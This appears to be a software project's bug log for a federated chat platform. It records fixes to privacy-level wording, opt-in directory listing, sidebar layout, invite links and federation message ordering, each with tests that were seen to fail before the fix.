  - *Presence reaches the server at once*: Settings opens its own signed-in connection (`/shared/relay-session.js`, as the Files page does) only when a choice is made, sends `{"type":"privacy_update","hide_presence":b}`, the frame the desktop sends, and shows the server's answer ("This server has it: you no longer appear online there."). With the key locked (no readable key on a standalone page) it says the chat tells the server; an open chat tab does at once (the storage event), and the chat tells every server on each connect, now from the presence switch, with or without a level (it re-sent the level's flag, which would undo a switch changed on its own).
  - *The directory switch* records the choice in the profile the chat sends, on top of the server's copy (as the Profile page does), and the page says so.
  - *The levels' words are keys* (`privacy.tier_<id>_name`, `_tagline`, `_description`; data/gui/privacy_tiers.json names them), so both apps' cards and both first-connect choosers read the same, and each app refuses a file naming a missing key (one Private level instead). Corrected on the way: Balanced's "invisible to the wider web" (its profile and its channel posts are not), every level's line about reading websites (a desktop switch, beside it with its own words), "Apply tier" and "Current tier: private" (now "Use this privacy level" and "Privacy level last used: Private", the level's name, not its id, on both apps), and the website's "Change it any time from..." lines, now true and pointing at Settings > Privacy.
  - *Tests*: `scripts/tests/privacy-web.test.js` (7 tests, in `just rig-tests`), each seen red against main's web/ and against a copy with one thing taken out (its header lists them): a person whose last level was Spotlight presses one button and is Private, with exactly one `privacy_update {hide_presence: true}` on the page's own connection; the presence switch alone, both ways; the directory switch alone; no readable key; the chat's re-send and storage listener; the relay's answer words and the frame both apps send, read back from relay.rs and privacy.rs; the page's controls by key. Desktop: `privacy::tests` (the shipped levels load in words by key; a missing key refuses the file).

## BUG-238: the Spotlight privacy level promises to promote a live stream, and nothing reads it (FIXED 2026-11-03 by removal, found 2026-11-03)

**Found by** the BUG-235 agent (2026-11-03). `promote_streaming`, set by the Spotlight tier, is read by nothing. A promise on screen that the app does not keep, the BUG-225/234/235 class. **The fix:** build what it says (the stream shown where the server lists who is live) or take the words off the tier until it is built; settings_used_lint does not see it because it is not a Settings-page control, so the fix also asks whether the lint should cover the tier cards.
- **What was true.** Spotlight's words were "Everything discoverable by choice: online presence, public directory listing, and your live-stream status shown so viewers can find you the moment you go live". Its two real switches were Open's (seen online, in the directory), and `promote_streaming` was read by nothing in either app: on the desktop's `PrivacyTier` and in the file, never sent, never stored, never shown.
- **FIXED (2026-11-03): the Spotlight level is gone from `data/gui/privacy_tiers.json`, with its field and its words, in both apps** (both draw their levels from that file; the desktop's `PrivacyTier` lost `promote_streaming`). With the promise gone it would have been Open under another name, and two cards that do the same thing tell a person they differ. Private, Balanced and Open remain. A person whose last level was Spotlight keeps their switches as they are (seen online, listed), which is what Spotlight set.
- **The lint now covers the levels** (`tests/settings_used_lint.rs`, `every_privacy_level_switch_is_read_by_both_apps`): every true/false field a level carries in the file must be a field of `PrivacyTier` and read (`.field`) by a src/ file that names `PrivacyTier`, and by a web/ script that loads the file, outside comments, strings and test code. Seen red with Spotlight and `promote_streaming` restored: "promote_streaming: read by nothing in the desktop app ...; read by nothing on the website ..."; and with the field in the file alone: "not a field of PrivacyTier in src/gui/pages/privacy.rs, so the desktop app drops it as it loads the file".
- **What building it would take.** Today, going live on a server is already announced to everyone connected to that server whatever their level (`stream_start` broadcasts `stream_info`, src/relay/handlers/stream.rs; one stream at a time per server, `RelayState::active_stream`), and the watch socket is open to anyone (src/relay/live.rs `sub_handler`). What Spotlight promised beyond that is being found where people look for people: (1) a switch both apps apply, kept where the server can enforce it: a key in the profile's privacy map (`"live": "shown"`), as the directory choice is, so it rides the profile both apps already send; (2) the relay showing a live, listed person who chose it as live in `/api/members` and its search (the title, when it started, the watch link), and never an unlisted one; (3) the servers this one is linked with told too, as a short-lived signed "live now" note next to the profile copy (`humanity_protocol::profile_copy`), withdrawn when the stream ends; (4) both apps' member directory and profile card drawing "Live now" with Watch.
- **Recommendation.** Build it as a rung of the member directory, on the profile privacy map (no new mechanism, server-enforced, off unless chosen), and bring the Spotlight level back the day it works, its field read by both apps (the lint holds that). Until then three levels say only what they do.

## BUG-239: the website's Profile page says locked fields are seen by "people you follow who follow you back"; following was removed (FIXED 2026-11-03, found 2026-11-03)

**Found by** the BUG-235 agent (2026-11-03). The follows graph was removed on 2026-08-24 (docs/ai/storage.md, removed tables); friends are client-held friendship passes. The words describe who can see a kept-for-friends field wrongly, which is a privacy statement. **The fix:** the shared words for "kept for friends" (`FIELDS_FOR_FRIENDS`, BUG-191), by key, in both apps.
- **What the code says (read 2026-11-03).** Following was not removed: the SERVER's follows table was (2026-08-24), and following lives on in each person's app, as sealed control messages between the two (engine/dm.rs `set_follow`, web chat-social.js); both apps call a mutual follow a friend ("Friends (you follow each other)"). Who sees a field kept for friends is decided by the relay, and only by a friendship pass: it shows the field to someone presenting a pass its owner gave them on that server and has not taken back (handlers/profile.rs `handle_profile_request`, handlers/friend_passes.rs `friend_pass`). Each app gives a pass to every mutual follow and with each contact request it sends (asking counts as following; engine/reach.rs `contact_request_puts`, web chat-dm-store.js `passesOwed`); Unfollow and Block withdraw it (`cert_revoke`). So the Profile page's "people you follow who follow you back" named the friends roughly but not who sees the field: the holder of a pass, on that server, which includes someone you sent a contact request.
- **Worse, on the same page:** the Network Profile's heading said the whole profile is "Visible to people you follow and who follow you back (friends)"; it is seen by everyone on a server the person uses (storage/profile.rs `get_public_profile`), and by the linked servers' copy while they are listed. And the Interests tab said "Shared with friends to help match you"; nothing on that tab leaves the browser.
- **FIXED (2026-11-03): one key for "kept for friends", `privacy.kept_for_friends`, in both apps:** "Kept for friends: only someone holding a friendship pass from you sees it, on the server where you gave the pass. Your app gives one to each person you follow who follows you back, and with each contact request you send. Unfollow and Block take it back." It stands under the locks on the website's Profile page (with "Public: everyone on this server can see it, and the servers this one is linked with too while you are in the public member directory.", `profile.lock_public_note`), and under "What everyone on a server you use can always see" in both apps' Settings > Privacy. "Friendship pass" is a new glossary entry (data/glossary.json), so the words open its card. The Network Profile's line, in both apps (`profile.network_seen_by`): "Everyone on a server you use can see this profile. While you are in the public member directory, the servers it is linked with keep a copy too, without what you keep for friends." The Interests tab: "Kept on this device only: nothing on this tab is sent to any server." (`profile.interests_kept_here`).
- **The sweep.** Every other follow word about who sees or reaches someone, in both apps and the Library (data/library/, docs/accord/), was checked against the same code and is true, so it stays: "Friends (you follow each other)" and "Follow back" (the chat's people list and profile card), quiet hours' "a friend (you follow each other)", the household and Safety pages' "people you follow who follow you back", the Friend Code glossary entry. The Library has no follow wording about who can see anything.
- **Test:** `scripts/tests/privacy-web.test.js` test 8 (both apps show the one key: the website's Profile and Settings pages by data-i18n, the desktop's Settings > Privacy by `t_marked`; the Profile page's two old sentences gone; the relay still decides by the owner's pass; the glossary has the term), seen red against main's profile.html and with the old lock note put back.

## BUG-240: before the first privacy choice, the desktop shows "Show others when I am online" and the directory as on, while the server keeps the person hidden (FIXED 2026-11-03 for presence; the directory box was true, found 2026-11-03)

**Found by** the BUG-237 agent (2026-11-03). Not operator-reported. Until the first-connect chooser is answered, the desktop app's Settings > Privacy shows both switches ticked (`hide_presence` defaults to off, so "Show others when I am online" reads on, and the directory to listed), but the relay keeps a new account hidden until a choice is made. Nothing is exposed; the screen says something untrue, the class of BUG-235. The website now shows "hidden" in that case. **The fix:** the desktop's defaults match what the server does (presence off and unlisted until a choice), with a test that a fresh config draws both switches off, seen red with today's defaults.
- **What was true (read 2026-11-03).** Presence, as reported: every server makes a new member presence-hidden (relay storage/members.rs `join_server_on` writes `hide_presence = 1`), and the desktop tells a server its presence only once a level is chosen (engine/frame_ws_poll.rs re-asserts it on each connect only with `privacy_tier` set), so until the first choice the person was hidden while the box read "Show others when I am online" ticked. The directory: NOT hidden, so "unlisted until a choice" was not what the server does. A server lists a member whose profile holds no directory choice (storage/members.rs `MEMBER_DIR_VISIBLE`: no profile row, or no `directory` key, is listed; its comment, from the 2026-06-12 audit, says "listed is the default and opt-out is explicit (you appear in a server's directory when you JOIN it)"), the desktop's box is set from that server's own copy once it comes (own_profile.rs `show`), and the website's `directoryListed` draws it ticked in the same case. The directory box told the truth; drawing it unticked would tell a person they are out of the public directory while they are in it, the dangerous direction of BUG-235.
- **FIXED (2026-11-03): "Show others when I am online" is off until a choice, in both of the desktop's defaults** (config.rs `online_status_visible`, `#[serde(default)]` in place of `default_true`; gui/mod.rs `Settings::default`), as the website draws it (`presenceHidden` null). A choice already made is in config.json (every save writes the field) and loads as it was: Open's tick stays, Private's stays off. The directory box is unchanged.
- **Tests**: `privacy::tests::a_fresh_install_draws_presence_hidden_as_a_server_keeps_it` (a headless frame of Settings > Privacy, reading the drawn tick marks, for `GuiState::default()` and for a first launch with no config.json), seen red with the old defaults: "a fresh install draws presence as hidden (GuiState::default)", left (true, true), right (true, false). `privacy::tests::a_choice_already_made_loads_as_it_was` (Open, Private, and the switch ticked with no level: the box shows the file and the next save keeps it; green both before and after, as it should be). config.rs `settings_that_used_to_vanish_now_round_trip` holds the new default ("online status is hidden until the person chooses", red with the old one) and round-trips both values.
- **Found on the way, a question for the operator (not changed here):** until the first-connect chooser is answered, a new member IS in that server's public member directory: `GET /api/members`, readable by anyone on the web without signing in (name, key, role, when they joined). Private, the level every chooser preselects, then takes them out. The levels' design says the default is maximum privacy (docs/history/2026-08-23-privacy-hardening.md), and only presence was made fail-private on the server. Making the directory fail-private too means the server must tell "never chose" from "chose listed", which look the same today (choosing listed REMOVES the `directory` key, desktop own_profile.rs `privacy_with_directory`, web privacy-tiers.js `setDirectory`), so it changes what both apps write, the relay's directory query and the copy sent to linked servers (`humanity_protocol::profile_copy::unlisted`), and everyone listed today without the word would drop out until they tick the box again. Recommendation: do it (protect the users, safe by default): both apps write `"directory": "listed"`, the relay and the profile copy treat only that word as listed, and the boxes keep reading the server's copy, so they stay true. **Done as BUG-241 (2026-11-03):** the directory is opt-in, so the directory box now draws unticked before a choice too, and is true.

## BUG-241: a new member is in the public member directory from the moment they join, before they choose a privacy level (FIXED 2026-11-03, found 2026-11-03)

**Found by** the BUG-240 agent (2026-11-03), reading `MEMBER_DIR_VISIBLE` in `src/relay/storage/members.rs`: no directory choice counts as listed, so `GET /api/members` (public, no sign-in) shows a new member's name, key, role and join date until they pick a level, while their presence is already hidden (`join_server_on` writes `hide_presence = 1`). CLAUDE.md's 2026-10-09 rule is safe by default ("people open up what they want"), so the orchestrator's call is to fix it. **The fix:** tell "never chose" apart from "chose listed": both apps write `"directory": "listed"` when a person lists themselves (today choosing listed REMOVES the key: desktop `privacy_with_directory`, web `setDirectory`), and the relay's directory query and `humanity_protocol::profile_copy::unlisted` treat only that word as listed. Everyone listed today drops out until they tick the box again (nobody uses the platform yet). Tests in both apps and the relay, and the protocol fixture moves with it.
- **FIXED (2026-11-03): a person is in a server's public directory, and their copy goes to the linked servers, only once they chose it: the word `"listed"` under `"directory"` in their privacy map.**
  - *One rule, every side.* `humanity_protocol::profile_copy::listed` is true only for `"directory": "listed"` (`DIRECTORY_LISTED`), and `unlisted` is its opposite: no key (never chose, or a profile saved before the fix), `"unlisted"`, any other word, a value that is not a word and a map that is not an object all make the copy for other servers the withdrawal. Its website twin is web/shared/profile-copy.js (`listed`, the same two constants, held to the Rust file's spelling by its test). The relay's directory query, `MEMBER_DIR_VISIBLE` (storage/members.rs), is `json_extract(p.privacy, '$.directory') = 'listed'`, so a member with no profile row is out of `/api/members`, its count, its search and the lookup by key.
  - *Both apps write the word, always.* The desktop's `privacy_with_directory` (own_profile.rs) writes `"listed"` or `"unlisted"` (it took the key out for listed); the website's `setDirectory` (privacy-tiers.js) and the Profile page's Save & Sync do the same. So the levels too: Open writes `"listed"`, Balanced and Private `"unlisted"`.
  - *The boxes say what the server does.* The desktop's directory box starts unticked (`profile_directory_listed: false`, gui/mod.rs) and follows each server's own copy by the same rule (`show`); the website's Settings > Privacy and Profile page draw it unticked unless this browser's profile says `"listed"` (the Profile page's markup no longer ticks it), and the chat keeps the Profile page's box in step by the same rule. The switch's words, both apps (`privacy.directory_does`), gain one sentence: "It is off until you turn it on." BUG-240's test now holds both switches unticked on a fresh install.
  - *What had to move with it.* (1) The admin dashboard's user count (`/api/admin/stats`, the website's admin page and the desktop's Relay Control) and a proposal's electorate (`/api/v2/proposals/{id}/tally`) counted the directory, which would now read zero; a zero electorate never reaches quorum. Both count every member (`Storage::member_total`), which also closes the denominator half of docs/design/signing-tiers.md B-F3 (a privacy choice moved the denominator). The public counts (`/api/members` total, `/api/members/count`, `/api/server-info` `member_count`) stay the directory's. (2) `/api/profile/{key}` answers not found for an account here with no profile here (it never chose here; its app draws the box unticked), as for any account not listed here; a copy held for a key with no account here is answered as its owner chose it on their own server. (3) A person's own `profile_request` with no profile here asks for no copy: the public copy of no profile is now the withdrawal, which `sign_wanted` would have asked for whenever a copy from another server is held, and `handle_profile_sign` keeps copies of stored profiles only.
  - *No compatibility code* (CLAUDE.md, before v1.0). Every profile listed before the fix has no word, so at the deploy its owner drops out of that server's directory and their key answers not found there at once; on their next connect with an updated app the server asks it for the withdrawal, which replaces the copy they signed before on every linked server. Ticking the box again lists them.
  - *Unchanged on purpose.* The chat's people list and a profile asked for by name (BUG-235: "Off does not hide your name or your profile from the people on a server you use").
  - *Readers of the directory that now find fewer people* (already so for anyone on Private or Balanced; now for everyone until they list themselves): "Lost your device?" finds an account by name only among listed people (web recovery-app.js `findAccount`, desktop settings/recovery_net.rs `find_account`; the words already offer the account ID instead), the recovery page names a friend by `/api/members/{key}` and shows the key's first characters for one not listed (`myFriends`), and the Trade page finds a person by name only when listed (it says to paste their key instead). Questions for the operator, in the fixing agent's report. The desktop's line "Ann accepts files only from friends" asked `GET /api/members/{key}` too: see the next bullet.
  - *Fixed on the way: the desktop asks for a DM peer's "accepts files" word on the socket.* Its attach step asked `GET /api/members/{key}`, so with the directory opt-in the line would never show for anyone not listed (and before, never for anyone on Private or Balanced). It now sends one `profile_request` by the person's name on the signed-in socket, as the website does (chat-messages.js `askAcceptsFiles`): every profile answer carries the word, listed or not (chat/attach_step.rs `ask_accepts`, `take_profile_answer`; engine/frame_ws_poll.rs hands it someone else's `profile_data`). Test `chat::attach_step::tests::the_word_is_asked_by_name_on_the_socket`, red against the old lookup: "one profile_request for her name, on the socket" (left [], right the frame).
  - *Tests, each seen red first.* Protocol: `profile_copy::tests::only_the_word_listed_lists_a_person` (red against the old rule: "never chose: no key in the map", Ann's copy, not the withdrawal), the copy and `sign_wanted` tables moved to the word with two new rows (a connect with no word and a listed copy out there asks for the withdrawal), the shared fixture (scripts/tests/fixtures/profile-copy-v1.json) regenerated with five cases, the never-chose one the withdrawal. Relay: storage `only_the_word_listed_lists_a_member` ("alice (joined, no profile) is not listed"); handlers `a_new_member_is_in_the_directory_only_once_they_choose_it` (through the real save and sign handlers and `GET /api/members`: left `(1, ["Ann"])`, right `(0, [])`), `a_profile_saved_before_the_word_counts_as_unlisted` (and its connect withdraws the copy signed back then), `no_profile_here_asks_for_no_copy_and_answers_nothing_for_her_key`, `the_admins_count_every_member_listed_or_not`, governance `the_electorate_is_every_member_listed_or_not` (left `Number(0)`, right 10). Website: profile-copy-web "only the word \"listed\" lists a person (BUG-241)", privacy-web 3 and 9 (Settings and the Profile page's own functions over a stand-in page), each red against main's web/. Desktop: `own_profile::tests::the_directory_choice_is_written_as_a_word_and_never_chosen_is_unlisted` ("ticked writes the word \"listed\"", left `{"location":"friends"}`, right `{"directory":"listed","location":"friends"}`) and BUG-240's `privacy::tests::a_fresh_install_draws_presence_hidden_as_a_server_keeps_it`, now both switches (left `(true, false)`, right `(false, false)`); the desktop's signing tests and the web's copy tests moved to a person listed by the word.

## BUG-242: the chat sidebar draws the active server's rooms tight and every other server's rooms loose (FIXED 2026-11-03, found 2026-11-03)

**Reported by the operator** (2026-11-03, two screenshots of the desktop app's chat sidebar, switching between united-humanity.us and public.guide): "For some reason the formatting changes depending on the active server. The active server everything is really tight. The inactive server channels are loose." The active server's rooms start at the panel's edge with no indent and rows packed together (a voice icon pushing one row's name right); another server's rooms are indented and spaced. **The cause:** `src/gui/pages/chat/left_panel.rs` draws the two with separate code, the active server's channel rows in one block and each other server's (`bg_channels`) in another, each with its own indent, row height and spacing. **The fix:** one channel-row drawer for every server, the same indent, height, spacing, badge and voice-mark place whichever server is active; a headless test that a room row on the active server and on another server have the same left edge and height, seen red with today's two paths; snapshots of both states.
- **FIXED (2026-11-03): one room row draws a room under every server, the active one and the others alike, a line of the body text tall and indented under its server's name.**
  - *The two paths, in numbers* (the test's red, at 100%): the active server's rooms were painted rows the theme's row height tall (15.9 points, shorter than a line of the 16.4-point body text), their names 16.4 points from the window's edge and a voice room's 30.4 (the mic in front of the name, and an unread dot the same way); another server's were labels in a horizontal layout, 32 points in (a 24-point indent), 22 points apart, with no ground of their own. Which server looked which swapped on every switch.
  - *One drawer.* `src/gui/pages/chat/channel_row.rs` `draw_room_row`, fixed slots like the server row above it: the voice column (`room_indent`: the small icon, the row's padding and a small gap, 25 points; the mic, the speaker while in the voice, or empty), `# name` and its marks (level badge, eye, node-graph), then the unread dot and the muted mark (Mute room's bell with a slash, which no room row showed before) at fixed places from the right edge. Every size is a theme token; the open room's bar is a new one, `row_accent_width` (3 points, the DM and scratchpad rows and the Commons rooms use it too). `left_panel.rs`'s two callers only decide what a click means: on the server the app is on, open the room or join or leave its voice; on another, switch there and land in the room (the voice mark too). The dead per-room gear (an empty click target since v0.187) and the dead Commons branch of the other servers' rows went with the old code.
  - *Loose, not tight:* the row is a line of the body text tall, never less than the theme's row height, which is what the other servers' rooms already were and what the operator called loose; it reads better and matches the tree under each server's name. The theme's row height alone is shorter than the text, which packed the active rows.
  - *The website* lists only its own server's rooms, so it had no second path; its voice rooms had the mic in front of the name, and now every room keeps the voice column (`web/chat/chat-ui.js` `renderServerList`, `.ch-voice-slot` in `web/chat/sidebar.css`).
  - *Held by* `src/gui/pages/chat/channel_row_tests.rs` `a_room_row_is_the_same_under_the_active_server_and_another` (the same left edge with and without voice, height, step from the server's name and to the next room, at 100% and 200% Font Size, with each server active) and `scripts/tests/chat-channels-web.test.js` `every room keeps the voice column, so a voice mark moves no name`, each seen red first; snapshots `tests/snapshots/chat_rooms_home_active.png` and `chat_rooms_second_active.png`. Design: `docs/design/chat-channels.md` section 6.

## BUG-243: the chat sidebar's scratchpad and voice-roster rows are shorter than a line of their own text (FIXED 2026-11-04, found 2026-11-03)

**Found by** the BUG-242 agent (2026-11-03). The theme's `row_height` (15.9 points in the shipped theme) is shorter than a line of the 16.4-point body text, so a row drawn exactly `row_height` tall packs its words together: BUG-242's class. BUG-242 fixed the room rows and the DM rows (a row is one line of body text tall, never less than the theme's row height); the scratchpad row and the voice-roster rows still use the bare `row_height`, and the Groups rows probably do (not checked). **The fix:** the same rule for every sidebar row, ideally through `chat/channel_row.rs`'s measure, with the BUG-242 test extended to them, seen red first.
- **FIXED (2026-11-04): every row of the chat's two sidebars is a line of the body text tall, through one measure,** `chat/channel_row.rs` `text_row_height` (a line of the body text, never less than the theme's row height or a mark), which the room rows and the DMs' name line already used.
  - *The rows, in numbers* (the test's red, at 100%, against a room row's 22.4 points): the scratchpad 15.9 (the theme's bare `row_height`), the people in a room's voice 12.4 (0.78 of it), the Commons rooms 14.3 (0.9 of it, `chat.rs`), the member list 15.9 (`chat/right_panel.rs`, the same bare height, so it was in the class too), and the Groups 26: not short but a server header's 24-point literal and a 2-point gap after each, so a group read as a header rather than a conversation. All five now take the measure; the Groups lost the gap, so they sit together like the DM rows.
  - *Held by* `src/gui/pages/chat/channel_row_tests.rs` `every_sidebar_row_is_a_line_of_body_text_tall` (the scratchpad by its own ground, the others by the step from one row to the next, the member list less the theme's `row_gap`, each against a room row drawn in the same frame, at 100% and 200% Font Size), seen red first with all five rows off: "rows not a line of the body text tall at 100% (a room row is 22.375): [("the scratchpad", 15.875), ("the voice roster", 12.375), ("the Commons rooms", 14.28125), ("the Groups", 26.0), ("the member list", 15.89875)]". Design: `docs/design/chat-channels.md` section 6.
  - *The website* draws these rows as text in CSS boxes, which are never shorter than their line, so it had no twin of the defect.

## BUG-244: another person's profile card can show no name, or the last card's name (FIXED 2026-11-03, found 2026-11-03)

**Reported by the operator** (2026-11-03, a screenshot of another person's profile card in the desktop chat, sent with the per-person controls request): a "?" in the avatar and an empty line beside the verified badge, the rest of the card (Offline, Friends, the key, the buttons) drawn as usual.
- **Cause.** The desktop card draws `GuiState::chat_user_modal_name`, which only the card's opener sets, and one opener did not: a direct message's right-click **View Profile** (`src/gui/pages/chat/left_panel.rs`) set the key and left the name as it was. At the start of a run that is empty (the operator's card: the avatar's initial falls back to "?"); after another card it is THAT person's name, a wrong name over the right key.
- **FIXED (2026-11-03), with rung 1 of the per-person controls (docs/design/per-person-controls.md, section 7).** The openers outside the message list go through one function, `modals.rs` `open_profile(state, key, name)`, which sets the key and the name together (the DM row passes the name its row shows; the voice roster and the member and friends lists too). The two inside the message list (a mention, a line's name) set the same three fields by hand, since the list holds a borrow of the state. And the card never draws an empty name: `modals.rs` `card_name` keeps an opener's name, else finds it from the key every frame (the member list, friends, the DM list, then the start of the key, `engine/dm.rs` `dm_display_name`), so a name learned after the card opened shows too. The website's card (`web/chat/chat-profile.js` `requestViewProfile`, `showViewProfileCard`) finds a missing name the same way (`profileCardName`: the member list, the DM list, the start of the key).
  - *Held by* `src/gui/pages/chat/person_controls_tests.rs` `the_card_never_draws_an_empty_name`: opened with no name over a stale "Ben", the card draws "Aria" from the DM list and "A" in the avatar; the member list's name first; someone nobody named gets the start of their key. Seen red 2026-11-03 with `open_profile` setting only the key and `card_name` drawing the stored name, as the old DM row did: "the DM list's name, not the last card's", left "Ben", right "Aria".

## BUG-245: the invite links always name united-humanity.us, whichever server they are for (FIXED 2026-11-04, found 2026-11-03)

**Recorded** in `docs/design/chat-channels.md` section 9 by the channel-links work (2026-11-03): the desktop server cog's "Copy Invite Link" (`src/gui/pages/chat/left_panel.rs`, `format!("https://united-humanity.us/chat")`) and Server Settings' invite link (`src/gui/pages/server_settings.rs`) built `https://united-humanity.us/chat` for every server, so an invite to public.guide, or to a server on a home network, sent people to united-humanity.us. The same defect Copy link had for rooms.
- **FIXED (2026-11-04): both show and copy the server's own chat address, `https://<the server>/chat`, the way Copy link builds a room's.** `src/gui/pages/chat/channel_link.rs` `invite_address` (the server's origin from `server_origin`, as the app dials it, and whether its host is public by `is_public_host`, the rules shared with the website's `web/shared/chat-links.js`) and `copy_invite_link`, which copies it and says so through the same words as Copy link (`chat.copy_link_done`, or `chat.copy_link_done_private` for a server with no public address: copied all the same, the notice saying it opens only on this computer or its home network). Server Settings draws the address, a line under it for a server with no public address (`chat.invite_private`), and the same button. Words by key (`chat.copy_invite_link` and its hint, `chat.invite_link_label`); the hint keeps the old tooltip's note that an invite-only server also needs a one-time code from an admin.
  - *Gone with it:* Server Settings' group branch, `https://united-humanity.us/chat/group/<id>`. No page of either app opens that address, and its condition (`resolve_group`, the profile card's key matched against the group ids) is never true for a person's key; a group's invite is its ticket, on the group's cog in the chat.
  - *The website* lists only its own server's chat and has no invite link, so there is nothing to mirror.
  - *Found on the way, not fixed here:* a right-click on the active server's row opens and closes its menu in the same frame. The row's right-click toggles the popup anchored on the cog (`popup_below_widget`, `PopupCloseBehavior::CloseOnClick`), and egui 0.31.1 closes such a popup on any click outside its anchor widget in that same frame (`containers/popup.rs`, lines 445 to 453). The cog's own left click works, so the test clicks the cog.
  - *Held by* `src/gui/pages/chat/channel_link_tests.rs` `the_invite_link_is_the_servers_own_chat_address` (the cog's item copies `https://home.example/chat` and says so; Server Settings shows and copies it; for `http://127.0.0.1:3210` both copy it, the page says the link opens only here and the notice says so too). Seen red 2026-11-04 with the buttons reading the new word over the old addresses: "the server cog's Copy invite link copies this server's chat address" (left `["https://united-humanity.us/chat"]`, right `["https://home.example/chat"]`); and with the cog fixed, "Server Settings shows this server's chat address".

## BUG-246: a right-click on the active server's row in the chat sidebar opens its menu and closes it in the same frame (FIXED 2026-11-04, found 2026-11-04)

**Found by** the BUG-245 agent (2026-11-04). The server row's menu is anchored on its cog with `CloseOnClick`, and egui 0.31.1 (`containers/popup.rs`, lines 445 to 453) closes such a menu on any click outside its anchor in that frame, so a right-click on the row opens it and closes it at once. A click on the cog itself works. **The fix:** open the right-click menu anchored where the pointer is (or on the row), not on the cog, with a headless test that a right-click leaves it open, seen red first. Also found then: `resolve_group` in Server Settings never matches anything (it compares a person's key against group ids) but still gates "Leave group"; a cleanup (BUG-247).
- **FIXED (2026-11-04): a right-click on the row opens the menu where the pointer is,** egui's own right-click menu, as a saved server's row and every room row already do (`src/gui/pages/chat/left_panel.rs`). The cog's click is unchanged (its menu under the cog). Both draw one function, `active_server_menu`, whose items close the menu they are in.
  - *The same defect, on the Groups rows:* a group's right-click toggled the menu anchored on the group's cog with `CloseOnClick` too, so it never showed either. Fixed the same way.
  - *Held by* `src/gui/pages/chat/channel_link_tests.rs` `a_right_click_on_a_server_or_group_row_leaves_its_menu_open` (a right-click on "Home server" leaves Copy invite link drawn, its click copies the server's chat address and closes the menu; a right-click on a group leaves Copy invite ticket drawn). Seen red 2026-11-04 with the rows as they were: "a right-click on the server row leaves its menu open"; then, with the server row fixed and the Groups not yet, "a right-click on a group's row leaves its menu open". The cog is still clicked by `the_invite_link_is_the_servers_own_chat_address`.
  - *The website* draws its menus as page elements of its own, not egui's popups, so it has no twin of this egui defect.

## BUG-247: Server Settings could take a group as its scope, from whatever profile card was open last, and offer a "Leave group" that left nothing (FIXED 2026-11-04 by removal, found 2026-11-04)

**Found by** the BUG-245 agent (2026-11-04, noted under BUG-246). `src/gui/pages/server_settings.rs` `resolve_group` took the profile card's key (`chat_user_modal_key`, a person's key) and looked for a group with that id; when one matched, the page's title read "Group: <name>" and its Disconnect became "Leave group", which only went back to Chat (`do_disconnect`'s group branch), leaving nothing.
- **What it was for.** v0.94 (2026-04-22) opened this page for a relay group, the scope read from that field ("modal context was set", its comment said) matched against the relay groups' ids. The relay groups were removed on 2026-08-23; the privacy sweep (v0.1200) pointed the lookup at the P2P groups, but nothing opens Server Settings for a group since then: a P2P group is left or disbanded from its own cog in the chat (press and hold), and has no server-side settings for this page to send. So the control could not be reached, except by a person's key matching a group id.
- **FIXED (2026-11-04) by removal:** `resolve_group`, the group scope, "Leave group" and `do_disconnect`'s group branch are gone; the page always names the server it is for, and its title reads "SERVER SETTINGS" (it was "SERVER / GROUP SETTINGS"). Disconnect from server is the one Disconnect path (`disconnect_active`, gui/connections.rs).
  - *Held by* `src/gui/pages/server_settings.rs` `server_settings_is_always_the_servers_whatever_card_was_open` (a group "g1" and the card's key "g1": no "Leave group", no "Group: Garden club", and Disconnect from server disconnects). Seen red 2026-11-04 with the scope as it was: "the page never offers to leave a group".
  - *The website* has no Server Settings group scope, so there is nothing to mirror.

## BUG-248: the website and the game level skills by two different XP curves (FIXED 2026-11-04, found 2026-11-03)

**Recorded** in `docs/design/respawn-and-revival.md` (Appendix C, item 5) by the respawn and revival design agent (2026-11-03). The game levels a skill by one rule, `SkillDef::xp_for_level` (`crates/humanity-systems/src/skills/mod.rs`): the XP to go from level L-1 to level L is the skill's base times L to the 1.5, rounded down. The website's Profile and Tasks pages levelled a person's skills from `data/skills/xp_curve.json`, which held another curve (100, 150, 225, ... each step 1.5 times the last), with the same numbers copied into each page for when the fetch fails. The same XP gave a different level on each.
- **FIXED (2026-11-04): the website's table is the game's rule.** `data/skills/xp_curve.json` gained its `base` (100, the most common base in skills.csv and the old table's first step) and holds the rule's steps for it (100, 282, 519, 800, 1118, 1469, 1852, 2262, 2700, 3162); the two pages' offline copies are the same numbers. Its highest level stays 10 for the website's real-life skills (a game skill's is its row in skills.csv, 15 to 30).
  - *Held by* `crates/humanity-systems/src/skills/mod.rs` `the_websites_xp_curve_is_the_games_rule` (the file's steps are `xp_for_level` at its base, level by level; on a difference it prints the right table; run by `just validate-data` too, through its `xp_curve` filter), seen red 2026-11-04 with the file as it was: "the website's table is the game's rule at base 100" (left [100, 150, 225, 338, 507, 760, 1140, 1710, 2565, 3848], right [100, 282, 519, 800, 1118, 1469, 1852, 2262, 2700, 3162]); and `scripts/tests/xp-curve-web.test.js` (in `just rig-tests`: both pages fetch the file and take its steps and highest level, and their offline copies are the file), seen red the same day with the file made the rule and the pages' copies as they were: "pages/tasks-app.js keeps the table for when it is offline".
  - *A person's saved XP* on the website (`hos_skills_v1` in the browser) is kept as it is: a level already reached stays, and the next step is the rule's.

## BUG-249: an edit or delete sent right after a line in a shared room could reach the linked servers before the line, which then kept the old words (FIXED 2026-11-04, found 2026-11-04)

**Found by** the agent making the flaky federation test deterministic (2026-11-04), from the test's own failure on 2026-10-25 (data/coordination/flaky-tests.jsonl): after a pause, B held a line Ann had deleted, at the end of its list ("before the pause", "during the pause 1", "during the pause 3", "during the pause 2 (edited)", "during the pause 5", "during the pause 4").
- **The defect.** A line in a shared room went to the linked servers from a spawned task (`src/relay/relay.rs`, `tokio::spawn(... forward_to_federation ...)`), which signs it with the server's key and only then numbers it into the federation outbox. The person's socket did not wait for it, so an edit or delete sent right after the line was handled first: `edit_own_message` and `delete_own_message` (handlers/federation_log.rs) rewrite or scrub the line's outbox entry, found none, and numbered their own event ahead of the line. A linked server then applied the delete (nothing to delete) and kept the line, words and all, or kept the line's old words after an edit; and this server's outbox kept the deleted words it should have scrubbed. The test's lines were numbered in a different order every run (3 before 2, 5 before 4 in the failure above), so it failed only when a delete overtook its line.
- **FIXED (2026-11-04): the line is numbered before the socket's next frame is read** (the forward is awaited in the chat handler, as an edit's and a delete's own events already were). A socket's frames are handled one at a time, so a line is always in the outbox before anything that changes it.
